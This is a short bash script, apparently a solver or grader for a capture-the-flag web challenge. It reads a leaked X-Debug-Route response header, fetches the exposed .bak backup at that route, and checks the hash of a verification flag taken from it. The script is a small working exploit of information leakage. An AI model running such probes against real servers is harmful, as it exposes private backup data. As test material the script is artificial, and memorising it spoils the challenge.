#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: Extract leaked route from response headers
ROUTE=$(curl -sS -D - -o /dev/null "${BASE_URL}/" | awk -F': ' 'tolower($1)=="x-debug-route"{gsub(/\r/,"",$2); print $2}')
if [[ -z "${ROUTE}" ]]; then
  echo "Expected X-Debug-Route header not found" >&2
  exit 1
fi

# Step 2: Fetch exposed .bak backup and extract verification_flag
FLAG=$(curl -sS "${BASE_URL}${ROUTE}.bak" | python3 -c "import json,sys; print(json.load(sys.stdin)['verification_flag'].strip())")
ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')

if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
